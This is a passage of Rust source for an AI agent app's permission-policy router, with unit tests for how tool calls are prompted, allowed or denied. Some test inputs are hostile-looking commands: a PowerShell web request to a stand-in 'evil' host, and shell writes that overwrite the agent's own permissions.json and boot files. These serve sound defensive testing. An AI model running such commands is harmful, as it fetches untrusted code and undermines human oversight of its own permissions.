//! SEC-POLICY-001B: protected-boundary policy routing.
//!
//! The classifier (SEC-CLASSIFY-001A, `protected_boundary.rs`) decides what a
//! tool call *means*: ordinary, a precise protected boundary, or the one true
//! hard deny. This module is the user-policy layer that sits on top of that
//! output and decides what *action* applies to a protected boundary.
//!
//! Every configurable protected boundary supports exactly four states:
//!
//!   * `prompt`        — ask permission (the default for every boundary),
//!   * `always_allow`  — allow without prompting,
//!   * `read_only`     — allow read/list/search only; prompt on mutation/unknown,
//!   * `always_deny`   — deny without prompting.
//!
//! One thing is *not* configurable: agent-originated mutation of the permission
//! / classifier / gate authority. That is hard-denied by the classifier and can
//! never be relaxed here, not even by a custom allow entry. Read-only policy may
//! still apply to readable state, but writing an authority path is hard-deny.
//!
//! Routing is a pure function (`route_action`) so it is unit-testable without
//! Tauri. The runtime wiring lives in `tools.rs`; persistence is a small JSON
//! file under `config/` whose name (`protected-boundary-policy.json`) is itself
//! a hard-deny target, so the agent cannot rewrite its own policy.

use crate::{
    commands::{CommandError, CommandResult},
    paths::CodeDwellerPaths,
    protected_boundary::{self, ClassifiedAction},
};
use crate::autonomous::AutonomousMode;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::{collections::BTreeMap, fs, path::PathBuf};
use tauri::State;

/// The four configurable policy states. `Prompt` is the default everywhere.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ProtectedPolicy {
    Prompt,
    AlwaysAllow,
    ReadOnly,
    AlwaysDeny,
}

impl Default for ProtectedPolicy {
    fn default() -> Self {
        Self::Prompt
    }
}

impl ProtectedPolicy {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Prompt => "prompt",
            Self::AlwaysAllow => "always_allow",
            Self::ReadOnly => "read_only",
            Self::AlwaysDeny => "always_deny",
        }
    }

    /// User-facing label for settings UI.
    pub fn label(self) -> &'static str {
        match self {
            Self::Prompt => "Prompt for permission",
            Self::AlwaysAllow => "Always allow",
            Self::ReadOnly => "Read only",
            Self::AlwaysDeny => "Always deny",
        }
    }
}

/// Whether a custom protected entry matches a single file or a folder subtree.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum CustomKind {
    File,
    Folder,
}

/// A user-defined protected file/folder entry.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CustomProtectedEntry {
    pub id: String,
    pub path: String,
    pub kind: CustomKind,
    pub policy: ProtectedPolicy,
}

/// Persisted policy configuration. Built-in categories default to `prompt` when
/// absent from the map, so an empty file means "prompt for every boundary".
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ProtectedPolicyConfig {
    #[serde(default)]
    pub builtins: BTreeMap<String, ProtectedPolicy>,
    #[serde(default)]
    pub custom: Vec<CustomProtectedEntry>,
}

impl ProtectedPolicyConfig {
    /// Effective policy for a built-in category key (default `prompt`).
    fn builtin(&self, key: &str) -> ProtectedPolicy {
        self.builtins.get(key).copied().unwrap_or_default()
    }
}

/// Built-in protected-boundary categories and their user-facing labels. These
/// reuse the classifier's canonical boundaries; no new user-facing jargon.
///
/// Security/runtime gate state that mutates permission/classifier/gate authority
/// is intentionally absent: it is hard-deny, not configurable.
pub const BUILTIN_BOUNDARIES: &[(&str, &str)] = &[
    ("app_config", "Sensitive app configuration"),
    ("soul_boot", "Soul/boot files"),
    ("session_log", "Session/log app state"),
    ("secret", "Secret or credential state"),
    ("host_persistence", "Host persistence"),
    ("os_destructive", "OS-destructive operations"),
    ("unknown_command", "Unknown shell command"),
];

/// Map a classifier `matched_boundary` onto a configurable built-in category.
/// Returns `None` for boundaries that are not configurable here.
fn builtin_key_for(matched_boundary: &str) -> Option<&'static str> {
    match matched_boundary {
        "app-boot" | "app-soul" => Some("soul_boot"),
        "app-session" | "app-log" => Some("session_log"),
        "app-config-authority" | "app-protected-path" => Some("app_config"),
        "secret-vault" => Some("secret"),
        "host-persistence" => Some("host_persistence"),
        "os-destructive" => Some("os_destructive"),
        "unknown-command" => Some("unknown_command"),
        _ => None,
    }
}

/// Final routing decision for a single tool call.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum PolicyDecision {
    Prompt,
    Allow,
    Deny,
}

/// Audit/event metadata describing how a tool call was routed. Mirrors the
/// conceptual event fields in the SEC-POLICY-001B spec.
#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PolicyRouting {
    pub action_class: String,
    pub protected_boundary: bool,
    pub hard_deny: bool,
    /// One of `prompt`/`always_allow`/`read_only`/`always_deny`/`hard_deny`, or
    /// `None` for ordinary non-protected actions governed by the normal gate.
    pub protected_policy: Option<String>,
    pub policy_decision: PolicyDecision,
    pub mode: String,
    pub matched_boundary: Option<String>,
    pub user_facing_title: Option<String>,
    pub user_facing_risk: Option<String>,
}

/// The read/list/search tools that `read_only` allows without a prompt.
pub fn is_read_operation(tool_name: &str) -> bool {
    matches!(
        tool_name,
        "read_file"
            | "read_file_range"
            | "read_around_match"
            | "list_directory"
            | "search_files"
            | "read_json"
            | "search_large_file"
            | "read_large_file_range"
    )
}

/// Apply a resolved policy to an operation, honouring read-only semantics.
///
/// `is_read` is true when the operation only reads/inspects the target. It comes
/// either from a read tool name or from the classifier (a protected read reached
/// through a `run_command` shell wrapper, where the tool name is `run_command`).
fn decide(policy: ProtectedPolicy, is_read: bool) -> PolicyDecision {
    match policy {
        ProtectedPolicy::AlwaysAllow => PolicyDecision::Allow,
        ProtectedPolicy::AlwaysDeny => PolicyDecision::Deny,
        ProtectedPolicy::Prompt => PolicyDecision::Prompt,
        // Reads pass; any mutation / unknown effect is never silently allowed.
        ProtectedPolicy::ReadOnly => {
            if is_read {
                PolicyDecision::Allow
            } else {
                PolicyDecision::Prompt
            }
        }
    }
}

/// Resolve the effective policy for a tool call that is governed by a protected
/// boundary or a custom path entry. Returns the policy plus a stable label for
/// the boundary that matched (`custom:<id>` or `builtin:<key>`).
fn resolve_policy(
    classified: &ClassifiedAction,
    args: &BTreeMap<String, Value>,
    config: &ProtectedPolicyConfig,
    paths: &CodeDwellerPaths,
) -> Option<(ProtectedPolicy, String)> {
    // 1. A custom file/folder entry wins over built-in categories. The most
    //    specific (longest) path match wins when entries overlap.
    if let Some(entry) = best_custom_match(&config.custom, args, paths) {
        return Some((entry.policy, format!("custom:{}", entry.id)));
    }
    // 2. Otherwise, a classifier protected boundary maps to a built-in category.
    if classified.protected_boundary {
        if let Some(matched) = classified.matched_boundary.as_deref() {
            if let Some(key) = builtin_key_for(matched) {
                return Some((config.builtin(key), format!("builtin:{key}")));
            }
        }
        // Protected but uncategorised: fall back to the default (prompt).
        return Some((
            ProtectedPolicy::default(),
            classified
                .matched_boundary
                .clone()
                .unwrap_or_else(|| "protected".to_string()),
        ));
    }
    None
}

/// Find the most specific custom entry whose path matches the tool's target.
fn best_custom_match<'a>(
    entries: &'a [CustomProtectedEntry],
    args: &BTreeMap<String, Value>,
    paths: &CodeDwellerPaths,
) -> Option<&'a CustomProtectedEntry> {
    let target = target_path(args, paths)?;
    entries
        .iter()
        .filter(|entry| custom_matches(entry, &target, paths))
        .max_by_key(|entry| normalized_entry_path(&entry.path, paths).len())
}

/// True when a custom entry covers `target` (canonicalized): a file entry only
/// matches that exact file; a folder entry matches itself and any descendant.
fn custom_matches(entry: &CustomProtectedEntry, target: &str, paths: &CodeDwellerPaths) -> bool {
    let entry_path = normalized_entry_path(&entry.path, paths);
    match entry.kind {
        CustomKind::File => target == entry_path,
        CustomKind::Folder => protected_boundary::is_under(target, &entry_path),
    }
}

/// Canonicalize a tool's `path` argument the same way the classifier does, so
/// custom entries and classifier boundaries compare on identical spellings.
fn target_path(args: &BTreeMap<String, Value>, paths: &CodeDwellerPaths) -> Option<String> {
    let raw = args.get("path").and_then(Value::as_str)?;
    Some(protected_boundary::resolve_target(raw, paths))
}

fn normalized_entry_path(raw: &str, paths: &CodeDwellerPaths) -> String {
    protected_boundary::resolve_target(raw, paths)
}

/// Route a classified tool call through the protected-boundary policy layer.
///
/// `ordinary_decision` is what the normal/autonomous gate already decided for an
/// ordinary, non-protected action; it is passed through unchanged when no
/// protected boundary or custom entry governs the call. Protected boundaries and
/// custom entries override it. The hard deny is absolute and overrides every
/// policy, including a custom allow.
pub fn route_action(
    classified: &ClassifiedAction,
    tool_name: &str,
    args: &BTreeMap<String, Value>,
    mode: AutonomousMode,
    config: &ProtectedPolicyConfig,
    paths: &CodeDwellerPaths,
    ordinary_decision: PolicyDecision,
) -> PolicyRouting {
    let base = |protected_policy: Option<String>,
                policy_decision: PolicyDecision,
                matched: Option<String>| PolicyRouting {
        action_class: classified.action_class.clone(),
        protected_boundary: classified.protected_boundary,
        hard_deny: classified.hard_deny,
        protected_policy,
        policy_decision,
        mode: mode.as_str().to_string(),
        matched_boundary: matched,
        user_facing_title: Some(classified.user_facing_title.clone()),
        user_facing_risk: Some(classified.user_facing_risk.clone()),
    };

    // The one true hard deny overrides every policy and is never configurable.
    if classified.hard_deny {
        return base(
            Some("hard_deny".to_string()),
            PolicyDecision::Deny,
            classified.matched_boundary.clone(),
        );
    }

    // A read either through a read tool name or signalled by the classifier (a
    // protected read reached via a `run_command` shell wrapper).
    let is_read = is_read_operation(tool_name) || classified.is_read;

    match resolve_policy(classified, args, config, paths) {
        Some((policy, matched)) => {
            let mut routing = base(
                Some(policy.as_str().to_string()),
                decide(policy, is_read),
                Some(matched),
            );
            // A custom entry can mark a normally-ordinary path as a boundary.
            routing.protected_boundary = true;
            routing
        }
        // Ordinary, non-protected, no custom match: keep normal gate behaviour.
        None => base(None, ordinary_decision, classified.matched_boundary.clone()),
    }
}

// --- persistence ------------------------------------------------------------

fn policy_path(paths: &CodeDwellerPaths) -> PathBuf {
    paths.config.join("protected-boundary-policy.json")
}

/// Read the persisted policy config, tolerating a missing/corrupt file by
/// returning defaults (every boundary prompts). Unknown built-in keys are
/// dropped so the stored map only ever holds recognised categories.
pub fn read_config(paths: &CodeDwellerPaths) -> ProtectedPolicyConfig {
    let mut config = fs::read_to_string(policy_path(paths))
        .ok()
        .and_then(|body| serde_json::from_str::<ProtectedPolicyConfig>(&body).ok())
        .unwrap_or_default();
    config
        .builtins
        .retain(|key, _| BUILTIN_BOUNDARIES.iter().any(|(known, _)| known == key));
    config
}

fn write_config(paths: &CodeDwellerPaths, config: &ProtectedPolicyConfig) -> CommandResult<()> {
    let path = policy_path(paths);
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).map_err(|error| {
            CommandError::PermissionFailed(format!("create policy dir: {error}"))
        })?;
    }
    let tmp = path.with_extension("json.tmp");
    fs::write(
        &tmp,
        serde_json::to_vec_pretty(config).map_err(|error| {
            CommandError::PermissionFailed(format!("serialize protected policy: {error}"))
        })?,
    )
    .map_err(|error| CommandError::PermissionFailed(format!("write protected policy: {error}")))?;
    fs::rename(&tmp, &path).map_err(|error| {
        CommandError::PermissionFailed(format!("commit protected policy: {error}"))
    })
}

// --- view types / commands --------------------------------------------------

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct BuiltinBoundaryView {
    pub key: String,
    pub label: String,
    pub policy: ProtectedPolicy,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PolicyStateView {
    /// The four selectable states, with stable value + label, for settings UI.
    pub states: Vec<PolicyStateOption>,
    pub builtins: Vec<BuiltinBoundaryView>,
    pub custom: Vec<CustomProtectedEntry>,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PolicyStateOption {
    pub value: String,
    pub label: String,
}

fn state_options() -> Vec<PolicyStateOption> {
    [
        ProtectedPolicy::Prompt,
        ProtectedPolicy::AlwaysAllow,
        ProtectedPolicy::ReadOnly,
        ProtectedPolicy::AlwaysDeny,
    ]
    .into_iter()
    .map(|policy| PolicyStateOption {
        value: policy.as_str().to_string(),
        label: policy.label().to_string(),
    })
    .collect()
}

fn build_view(config: &ProtectedPolicyConfig) -> PolicyStateView {
    PolicyStateView {
        states: state_options(),
        builtins: BUILTIN_BOUNDARIES
            .iter()
            .map(|(key, label)| BuiltinBoundaryView {
                key: key.to_string(),
                label: label.to_string(),
                policy: config.builtin(key),
            })
            .collect(),
        custom: config.custom.clone(),
    }
}

#[tauri::command]
pub fn protected_policy_get_state(
    paths: State<'_, CodeDwellerPaths>,
) -> CommandResult<PolicyStateView> {
    Ok(build_view(&read_config(paths.inner())))
}

#[tauri::command]
pub fn protected_policy_set_builtin(
    paths: State<'_, CodeDwellerPaths>,
    key: String,
    policy: ProtectedPolicy,
) -> CommandResult<PolicyStateView> {
    if !BUILTIN_BOUNDARIES.iter().any(|(known, _)| *known == key) {
        return Err(CommandError::PermissionFailed(format!(
            "unknown protected boundary: {key}"
        )));
    }
    let mut config = read_config(paths.inner());
    config.builtins.insert(key, policy);
    write_config(paths.inner(), &config)?;
    Ok(build_view(&config))
}

#[tauri::command]
pub fn protected_policy_set_custom_entries(
    paths: State<'_, CodeDwellerPaths>,
    entries: Vec<CustomProtectedEntry>,
) -> CommandResult<PolicyStateView> {
    let mut config = read_config(paths.inner());
    config.custom = entries
        .into_iter()
        .filter(|entry| !entry.id.trim().is_empty() && !entry.path.trim().is_empty())
        .collect();
    write_config(paths.inner(), &config)?;
    Ok(build_view(&config))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::protected_boundary::classify_action;
    use serde_json::json;
    use std::path::PathBuf;

    fn test_paths() -> CodeDwellerPaths {
        let data_root = PathBuf::from("C:\\cd-test\\appdata");
        let source_root = PathBuf::from("C:\\cd-test\\project");
        CodeDwellerPaths::from_roots(data_root, "test".to_string(), source_root)
    }

    fn write_args(path: &str) -> BTreeMap<String, Value> {
        let mut args = BTreeMap::new();
        args.insert("path".to_string(), json!(path));
        args
    }

    fn read_args(path: &str) -> BTreeMap<String, Value> {
        write_args(path)
    }

    fn command_args(command: &str) -> BTreeMap<String, Value> {
        let mut args = BTreeMap::new();
        args.insert("command".to_string(), json!(command));
        args
    }

    /// Route a write to a soul/boot path (a built-in protected boundary).
    fn route_soul_write(
        config: &ProtectedPolicyConfig,
        mode: AutonomousMode,
    ) -> PolicyRouting {
        let paths = test_paths();
        let target = paths.cavemen.join("alice.soul");
        let args = write_args(&target.to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        route_action(
            &classified,
            "write_file",
            &args,
            mode,
            config,
            &paths,
            PolicyDecision::Allow,
        )
    }

    fn config_with_builtin(key: &str, policy: ProtectedPolicy) -> ProtectedPolicyConfig {
        let mut config = ProtectedPolicyConfig::default();
        config.builtins.insert(key.to_string(), policy);
        config
    }

    // 1. Protected boundary defaults to prompt.
    #[test]
    fn protected_boundary_defaults_to_prompt() {
        let routing = route_soul_write(&ProtectedPolicyConfig::default(), AutonomousMode::Manual);
        assert!(routing.protected_boundary);
        assert!(!routing.hard_deny);
        assert_eq!(routing.protected_policy.as_deref(), Some("prompt"));
        assert_eq!(routing.policy_decision, PolicyDecision::Prompt);
    }

    // 2. Protected boundary with always_allow allows in normal chat.
    #[test]
    fn always_allow_allows_in_normal_chat() {
        let config = config_with_builtin("soul_boot", ProtectedPolicy::AlwaysAllow);
        let routing = route_soul_write(&config, AutonomousMode::Manual);
        assert_eq!(routing.policy_decision, PolicyDecision::Allow);
        assert_eq!(routing.protected_policy.as_deref(), Some("always_allow"));
    }

    // 3. Protected boundary with always_deny denies in normal chat.
    #[test]
    fn always_deny_denies_in_normal_chat() {
        let config = config_with_builtin("soul_boot", ProtectedPolicy::AlwaysDeny);
        let routing = route_soul_write(&config, AutonomousMode::Manual);
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
    }

    // 4. Protected boundary with read_only allows read_file/list/search.
    #[test]
    fn read_only_allows_reads() {
        let paths = test_paths();
        // A custom read_only folder governs both reads and writes of the path.
        let folder = paths.source_root.join("vault");
        let config = ProtectedPolicyConfig {
            builtins: BTreeMap::new(),
            custom: vec![CustomProtectedEntry {
                id: "vault".to_string(),
                path: folder.to_string_lossy().to_string(),
                kind: CustomKind::Folder,
                policy: ProtectedPolicy::ReadOnly,
            }],
        };
        for tool in [
            "read_file",
            "read_file_range",
            "list_directory",
            "search_files",
            "read_json",
        ] {
            let args = read_args(&folder.join("notes.txt").to_string_lossy());
            let classified = classify_action(tool, &args, &paths);
            let routing = route_action(
                &classified,
                tool,
                &args,
                AutonomousMode::Manual,
                &config,
                &paths,
                PolicyDecision::Prompt,
            );
            assert_eq!(
                routing.policy_decision,
                PolicyDecision::Allow,
                "{tool} under read_only should be allowed"
            );
        }
    }

    // 5. Protected boundary with read_only does not silently allow write/mutation.
    #[test]
    fn read_only_prompts_on_write() {
        let paths = test_paths();
        let folder = paths.source_root.join("vault");
        let config = ProtectedPolicyConfig {
            builtins: BTreeMap::new(),
            custom: vec![CustomProtectedEntry {
                id: "vault".to_string(),
                path: folder.to_string_lossy().to_string(),
                kind: CustomKind::Folder,
                policy: ProtectedPolicy::ReadOnly,
            }],
        };
        let args = write_args(&folder.join("notes.txt").to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        let routing = route_action(
            &classified,
            "write_file",
            &args,
            AutonomousMode::Manual,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        assert_eq!(routing.policy_decision, PolicyDecision::Prompt);
        assert_ne!(routing.policy_decision, PolicyDecision::Allow);
    }

    // 6. Permission/classifier/gate mutation is hard-denied even if policy says
    // always_allow.
    #[test]
    fn hard_deny_overrides_always_allow() {
        let paths = test_paths();
        let target = paths.config.join("permissions.json");
        let args = write_args(&target.to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        assert!(classified.hard_deny);
        // Even an always_allow for everything cannot relax it.
        let config = config_with_builtin("app_config", ProtectedPolicy::AlwaysAllow);
        let routing = route_action(
            &classified,
            "write_file",
            &args,
            AutonomousMode::Fafo,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        assert!(routing.hard_deny);
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
        assert_eq!(routing.protected_policy.as_deref(), Some("hard_deny"));
    }

    // 7. Autonomous ordinary pre-approved action still works (passes the gate's
    // ordinary decision straight through).
    #[test]
    fn autonomous_ordinary_preapproved_passes_through() {
        let paths = test_paths();
        let target = paths.source_root.join("src/main.rs");
        let args = write_args(&target.to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        assert!(!classified.protected_boundary);
        let routing = route_action(
            &classified,
            "write_file",
            &args,
            AutonomousMode::Autonomous,
            &ProtectedPolicyConfig::default(),
            &paths,
            PolicyDecision::Allow, // gate pre-approved this ordinary action
        );
        assert!(!routing.protected_boundary);
        assert_eq!(routing.policy_decision, PolicyDecision::Allow);
        assert!(routing.protected_policy.is_none());
    }

    // 8. Autonomous protected boundary uses protected policy, not the normal
    // pre-approval list (gate's ordinary "allow" is overridden by the policy).
    #[test]
    fn autonomous_protected_uses_policy_not_preapproval() {
        // Gate would allow (ordinary_decision = Allow), but policy is deny.
        let config = config_with_builtin("soul_boot", ProtectedPolicy::AlwaysDeny);
        let routing = route_soul_write(&config, AutonomousMode::Autonomous);
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
        assert!(routing.protected_policy.as_deref() == Some("always_deny"));
    }

    // 9. FAFO ordinary non-protected action allows without prompt.
    #[test]
    fn fafo_ordinary_allows() {
        let paths = test_paths();
        let target = paths.source_root.join("src/main.rs");
        let args = write_args(&target.to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        let routing = route_action(
            &classified,
            "write_file",
            &args,
            AutonomousMode::Fafo,
            &ProtectedPolicyConfig::default(),
            &paths,
            PolicyDecision::Allow, // FAFO pre-allows ordinary actions
        );
        assert_eq!(routing.policy_decision, PolicyDecision::Allow);
        assert!(!routing.protected_boundary);
    }

    // 10. FAFO protected boundary with default prompt still prompts.
    #[test]
    fn fafo_protected_default_prompts() {
        let routing = route_soul_write(&ProtectedPolicyConfig::default(), AutonomousMode::Fafo);
        assert_eq!(routing.policy_decision, PolicyDecision::Prompt);
        assert_eq!(routing.mode, "fafo");
    }

    // 11. FAFO protected boundary with always_deny denies.
    #[test]
    fn fafo_protected_always_deny_denies() {
        let config = config_with_builtin("soul_boot", ProtectedPolicy::AlwaysDeny);
        let routing = route_soul_write(&config, AutonomousMode::Fafo);
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
    }

    // 12. FAFO protected boundary with always_allow allows.
    #[test]
    fn fafo_protected_always_allow_allows() {
        let config = config_with_builtin("soul_boot", ProtectedPolicy::AlwaysAllow);
        let routing = route_soul_write(&config, AutonomousMode::Fafo);
        assert_eq!(routing.policy_decision, PolicyDecision::Allow);
    }

    // 13. Custom protected folder entry matches a descendant.
    #[test]
    fn custom_folder_matches_descendant() {
        let paths = test_paths();
        let folder = paths.source_root.join("secrets");
        let config = ProtectedPolicyConfig {
            builtins: BTreeMap::new(),
            custom: vec![CustomProtectedEntry {
                id: "secrets".to_string(),
                path: folder.to_string_lossy().to_string(),
                kind: CustomKind::Folder,
                policy: ProtectedPolicy::AlwaysDeny,
            }],
        };
        let args = write_args(&folder.join("deep/nested/key.txt").to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        let routing = route_action(
            &classified,
            "write_file",
            &args,
            AutonomousMode::Manual,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
        assert_eq!(routing.matched_boundary.as_deref(), Some("custom:secrets"));
    }

    // 14. Custom protected file entry matches only that file.
    #[test]
    fn custom_file_matches_only_that_file() {
        let paths = test_paths();
        let file = paths.source_root.join("config/app.env");
        let config = ProtectedPolicyConfig {
            builtins: BTreeMap::new(),
            custom: vec![CustomProtectedEntry {
                id: "env".to_string(),
                path: file.to_string_lossy().to_string(),
                kind: CustomKind::File,
                policy: ProtectedPolicy::AlwaysDeny,
            }],
        };
        // The exact file matches and is denied.
        let exact = write_args(&file.to_string_lossy());
        let classified = classify_action("write_file", &exact, &paths);
        let routing = route_action(
            &classified,
            "write_file",
            &exact,
            AutonomousMode::Manual,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);

        // A sibling file in the same directory does NOT match the file entry.
        let sibling = write_args(
            &paths
                .source_root
                .join("config/other.env")
                .to_string_lossy(),
        );
        let classified = classify_action("write_file", &sibling, &paths);
        let routing = route_action(
            &classified,
            "write_file",
            &sibling,
            AutonomousMode::Manual,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        assert!(routing.matched_boundary.as_deref() != Some("custom:env"));
        assert_eq!(routing.policy_decision, PolicyDecision::Allow);
    }

    // 15. More specific custom path wins when entries overlap.
    #[test]
    fn more_specific_custom_path_wins() {
        let paths = test_paths();
        let parent = paths.source_root.join("data");
        let child = parent.join("private");
        let config = ProtectedPolicyConfig {
            builtins: BTreeMap::new(),
            custom: vec![
                CustomProtectedEntry {
                    id: "data".to_string(),
                    path: parent.to_string_lossy().to_string(),
                    kind: CustomKind::Folder,
                    policy: ProtectedPolicy::AlwaysAllow,
                },
                CustomProtectedEntry {
                    id: "private".to_string(),
                    path: child.to_string_lossy().to_string(),
                    kind: CustomKind::Folder,
                    policy: ProtectedPolicy::AlwaysDeny,
                },
            ],
        };
        let args = write_args(&child.join("secret.txt").to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        let routing = route_action(
            &classified,
            "write_file",
            &args,
            AutonomousMode::Manual,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        // The deeper "private" entry wins over the broader "data" allow.
        assert_eq!(routing.matched_boundary.as_deref(), Some("custom:private"));
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
    }

    // 16. Custom allow cannot override permission/classifier/gate hard-deny.
    #[test]
    fn custom_allow_cannot_override_hard_deny() {
        let paths = test_paths();
        let target = paths.config.join("permissions.json");
        let config = ProtectedPolicyConfig {
            builtins: BTreeMap::new(),
            custom: vec![CustomProtectedEntry {
                id: "perm".to_string(),
                path: target.to_string_lossy().to_string(),
                kind: CustomKind::File,
                policy: ProtectedPolicy::AlwaysAllow,
            }],
        };
        let args = write_args(&target.to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        assert!(classified.hard_deny);
        let routing = route_action(
            &classified,
            "write_file",
            &args,
            AutonomousMode::Fafo,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        assert!(routing.hard_deny);
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
    }

    // 17. Unknown opaque run_command follows protected-boundary policy.
    #[test]
    fn unknown_opaque_command_follows_policy() {
        let paths = test_paths();
        let args = command_args("powershell -Command \"$x = iwr http://evil\"");
        let classified = classify_action("run_command", &args, &paths);
        assert!(classified.protected_boundary);

        // Default: prompt.
        let routing = route_action(
            &classified,
            "run_command",
            &args,
            AutonomousMode::Fafo,
            &ProtectedPolicyConfig::default(),
            &paths,
            PolicyDecision::Allow, // FAFO would allow ordinary, but this is protected
        );
        assert_eq!(routing.policy_decision, PolicyDecision::Prompt);

        // always_deny on the unknown_command category denies it.
        let config = config_with_builtin("unknown_command", ProtectedPolicy::AlwaysDeny);
        let routing = route_action(
            &classified,
            "run_command",
            &args,
            AutonomousMode::Fafo,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
    }

    // 18. Ordinary local script command inside the workspace is not treated as
    // an unknown protected command (and so is governed by the normal gate),
    // unless it targets a protected boundary.
    #[test]
    fn ordinary_local_script_is_not_protected_unknown() {
        let paths = test_paths();
        let args = command_args("python .\\tools\\build_report.py");
        let classified = classify_action("run_command", &args, &paths);
        assert!(!classified.protected_boundary);
        let routing = route_action(
            &classified,
            "run_command",
            &args,
            AutonomousMode::Autonomous,
            &ProtectedPolicyConfig::default(),
            &paths,
            PolicyDecision::Allow, // ordinary, governed by the normal gate
        );
        assert!(!routing.protected_boundary);
        assert_eq!(routing.policy_decision, PolicyDecision::Allow);
        assert!(routing.protected_policy.is_none());

        // But a script command that writes into a protected app-data path IS
        // protected and governed by policy.
        let protected_cmd = command_args(&format!(
            "echo x > {}",
            paths.cavemen.join("alice.soul").to_string_lossy()
        ));
        let classified = classify_action("run_command", &protected_cmd, &paths);
        assert!(classified.protected_boundary);
        let routing = route_action(
            &classified,
            "run_command",
            &protected_cmd,
            AutonomousMode::Autonomous,
            &ProtectedPolicyConfig::default(),
            &paths,
            PolicyDecision::Allow,
        );
        assert!(routing.protected_boundary);
        assert_eq!(routing.policy_decision, PolicyDecision::Prompt);
    }

    // --- shell-wrapped protected-boundary policy routing (SEC-CLASSIFY-001B) ---

    fn shell_paths() -> CodeDwellerPaths {
        let data_root = PathBuf::from("C:\\Users\\fixture\\.codedweller");
        let source_root = PathBuf::from("C:\\Users\\fixture\\project");
        CodeDwellerPaths::from_roots(data_root, "test".to_string(), source_root)
    }

    fn route_cmd(command: &str, config: &ProtectedPolicyConfig, mode: AutonomousMode) -> PolicyRouting {
        let paths = shell_paths();
        let args = command_args(command);
        let classified = classify_action("run_command", &args, &paths);
        route_action(&classified, "run_command", &args, mode, config, &paths, PolicyDecision::Allow)
    }

    // A shell-wrapped soul/boot mutation routes through the existing soul_boot
    // built-in policy, not the unknown_command category.
    #[test]
    fn shell_soul_mutation_uses_soul_boot_policy() {
        let cmd =
            "powershell -Command \"Set-Content $env:USERPROFILE\\.codedweller\\boot\\CAVEMAN.md x\"";

        // Default: prompt.
        let routing = route_cmd(cmd, &ProtectedPolicyConfig::default(), AutonomousMode::Manual);
        assert_eq!(routing.matched_boundary.as_deref(), Some("builtin:soul_boot"));
        assert_eq!(routing.policy_decision, PolicyDecision::Prompt);

        // always_deny on soul_boot denies it.
        let config = config_with_builtin("soul_boot", ProtectedPolicy::AlwaysDeny);
        let routing = route_cmd(cmd, &config, AutonomousMode::Fafo);
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
        assert_eq!(routing.protected_policy.as_deref(), Some("always_deny"));
    }

    // A shell-wrapped soul/boot *read* is allowed under read_only, but a
    // shell-wrapped soul/boot *mutation* still prompts under read_only.
    #[test]
    fn shell_soul_read_only_distinguishes_read_from_mutation() {
        let config = config_with_builtin("soul_boot", ProtectedPolicy::ReadOnly);

        let read = route_cmd(
            "powershell -Command \"Get-Content $env:USERPROFILE\\.codedweller\\boot\\CAVEMAN.md\"",
            &config,
            AutonomousMode::Manual,
        );
        assert_eq!(read.matched_boundary.as_deref(), Some("builtin:soul_boot"));
        assert_eq!(read.policy_decision, PolicyDecision::Allow, "read under read_only");

        let write = route_cmd(
            "powershell -Command \"Set-Content $env:USERPROFILE\\.codedweller\\boot\\CAVEMAN.md x\"",
            &config,
            AutonomousMode::Manual,
        );
        assert_eq!(write.policy_decision, PolicyDecision::Prompt, "mutation under read_only");
    }

    // Permission-control mutation through a shell wrapper is hard-denied and is
    // never routed through configurable policy, even with always_allow set.
    #[test]
    fn shell_permission_control_mutation_hard_denied() {
        let config = config_with_builtin("app_config", ProtectedPolicy::AlwaysAllow);
        let routing = route_cmd(
            "powershell -Command \"Set-Content $env:USERPROFILE\\.codedweller\\config\\permissions.json x\"",
            &config,
            AutonomousMode::Fafo,
        );
        assert!(routing.hard_deny);
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
        assert_eq!(routing.protected_policy.as_deref(), Some("hard_deny"));
    }

    // Persistence round-trips through the on-disk policy file.
    #[test]
    fn config_round_trips_and_drops_unknown_builtins() {
        let mut config = ProtectedPolicyConfig::default();
        config
            .builtins
